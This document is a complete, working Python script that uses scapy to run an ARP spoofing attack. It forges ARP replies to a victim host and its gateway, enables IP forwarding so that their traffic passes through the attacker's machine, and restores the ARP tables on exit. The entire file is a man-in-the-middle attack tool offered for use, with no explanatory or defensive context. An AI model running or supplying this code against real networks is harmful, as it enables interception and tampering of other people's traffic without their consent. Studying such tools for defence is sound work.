#!/usr/bin/env python3

import scapy.all as sc
import time
import sys
import os
import argparse

def get_mac(ip):
    arp_request = sc.ARP(pdst=ip)
    broadcast = sc.Ether(dst="ff:ff:ff:ff:ff:ff")
    arp_request_broadcast = broadcast / arp_request
    answered_list = sc.srp(arp_request_broadcast, timeout=1, iface="eth0", verbose=False)[0]
    
    if answered_list:
        return answered_list[0][1].hwsrc
    else:
        print(f"Could not find MAC address for {ip}")
        return None

def spoof(target_ip, spoof_ip, target_mac):
    arp_reply = sc.ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip)
    ether_frame = sc.Ether(dst=target_mac) / arp_reply
    sc.sendp(ether_frame, iface="eth0", verbose=False)

def restore(destination_ip, source_ip, dest_mac, source_mac):
    arp_reply = sc.ARP(op=2, pdst=destination_ip, hwdst=dest_mac, psrc=source_ip, hwsrc=source_mac)
    ether_frame = sc.Ether(dst=dest_mac) / arp_reply
    sc.sendp(ether_frame, iface="eth0", count=4, verbose=False)

def enable_ip_forwarding():
    print("Enabling IP forwarding...")
    os.system("echo 1 > /proc/sys/net/ipv4/ip_forward")

def disable_ip_forwarding():
    print("Disabling IP forwarding...")
    os.system("echo 0 > /proc/sys/net/ipv4/ip_forward")

def main():
    parser = argparse.ArgumentParser(description="ARP Spoofing Tool")
    parser.add_argument("-t", "--target", required=True, help="Victim/Target IP")
    parser.add_argument("-g", "--gateway", required=True, help="Gateway IP")
    args = parser.parse_args()

    target_ip = args.target
    gateway_ip = args.gateway

    target_mac = get_mac(target_ip)
    gateway_mac = get_mac(gateway_ip)

    if not target_mac or not gateway_mac:
        print("Exiting. Could not resolve MAC addresses.")
        sys.exit(1)

    print(f"Target: {target_ip} at {target_mac}")
    print(f"Gateway: {gateway_ip} at {gateway_mac}")

    try:
        enable_ip_forwarding()
        sent_packets_count = 0
        while True:
            spoof(target_ip, gateway_ip, target_mac)
            spoof(gateway_ip, target_ip, gateway_mac)
            
            sent_packets_count += 2
            print(f"\r[+] Packets sent: {sent_packets_count}", end="")
            time.sleep(2)

    except KeyboardInterrupt:
        print("\nDetected CTRL+C ... Restoring ARP tables ...")
    finally:
        disable_ip_forwarding()
        restore(target_ip, gateway_ip, target_mac, gateway_mac)
        restore(gateway_ip, target_ip, gateway_mac, target_mac)
        print("ARP tables restored. Exiting.")

if __name__ == "__main__":
    if os.geteuid() != 0:
        print("This script must be run as root.")
        sys.exit(1)
    main()
